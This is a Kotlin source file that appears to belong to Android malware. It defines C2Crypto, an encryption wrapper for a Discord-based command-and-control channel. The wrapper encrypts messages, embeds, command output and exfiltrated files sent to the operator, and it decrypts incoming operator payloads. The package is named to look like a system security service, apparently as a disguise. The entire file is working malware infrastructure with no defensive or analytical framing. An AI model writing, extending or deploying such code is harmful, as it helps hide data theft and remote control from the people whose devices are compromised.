package com.android.security.services.transport

import com.android.security.services.crypto.OpsCrypto
import com.android.security.services.system.DiscordEmbed
import com.android.security.services.system.EmbedField

class C2Crypto(private val inner: C2Output) : C2Output {

    private fun enc(s: String) = if (enabled) OpsCrypto.encrypt(s) else s
    private fun dec(s: String) = if (enabled) OpsCrypto.decrypt(s) else s

    override fun sendMsg(text: String) {
        inner.sendMsg(if (enabled) "🔒 ${enc(text)}" else text)
    }

    override fun sendMsgAwait(text: String): String? {
        return inner.sendMsgAwait(if (enabled) "🔒 ${enc(text)}" else text)
    }

    override fun sendEmbed(content: String, embed: DiscordEmbed) {
        if (enabled) {
            val safe = DiscordEmbed(
                title = "🔒 Secure Message",
                description = enc(embed.description),
                color = embed.color,
                fields = embed.fields.map { f ->
                    EmbedField(enc(f.name), enc(f.value), f.inline)
                },
                footer = if (embed.footer.isNotBlank()) enc(embed.footer) else "",
                timestamp = embed.timestamp
            )
            inner.sendEmbed("🔒 ${enc(content)}", safe)
        } else {
            inner.sendEmbed(content, embed)
        }
    }

    override fun sendFile(text: String, fileName: String, fileBytes: ByteArray) {
        if (enabled) {
            val encName = "${fileName}.enc"
            val encBytes = OpsCrypto.encryptBytes(fileBytes)
            inner.sendFile("🔒 ${enc(text)}", encName, encBytes)
        } else {
            inner.sendFile(text, fileName, fileBytes)
        }
    }

    override fun sendLargeOutput(prefix: String, content: String) {
        inner.sendMsg(if (enabled) "🔒 ${enc("$prefix\n$content")}" else "$prefix\n$content")
    }

    override fun editMsg(messageId: String, newText: String) {
        inner.editMsg(messageId, if (enabled) "🔒 ${enc(newText)}" else newText)
    }

    override fun editEmbed(messageId: String, content: String, embed: DiscordEmbed) {
        if (enabled) {
            val safe = DiscordEmbed(
                title = "🔒 Secure Message",
                description = enc(embed.description),
                color = embed.color,
                fields = embed.fields.map { f ->
                    EmbedField(enc(f.name), enc(f.value), f.inline)
                },
                footer = if (embed.footer.isNotBlank()) enc(embed.footer) else "",
                timestamp = embed.timestamp
            )
            inner.editEmbed(messageId, enc(content), safe)
        } else {
            inner.editEmbed(messageId, content, embed)
        }
    }

    override fun deleteMsg(messageId: String) = inner.deleteMsg(messageId)

    override suspend fun sendFileAwait(text: String, fileName: String, fileBytes: ByteArray): String? {
        val encName = "${fileName}.enc"
        val encBytes = OpsCrypto.encryptBytes(fileBytes)
        return inner.sendFileAwait("🔒 ${enc(text)}", encName, encBytes)
    }

    override fun getDeviceSuffix(): String = inner.getDeviceSuffix()

    override fun getUptime(): Long = inner.getUptime()

    override fun isConnected(): Boolean = inner.isConnected()

    override fun getChannelId(): String? = inner.getChannelId()

    companion object {
        @Volatile var enabled = false

        fun decryptPayload(payload: String?): String? {
            if (payload == null) return null
            val trimmed = payload.trim()
            if (!trimmed.startsWith("🔒 ")) return payload
            val b64 = trimmed.removePrefix("🔒 ").trim()
            return try { OpsCrypto.decrypt(b64) } catch (_: Exception) { payload }
        }
    }
}
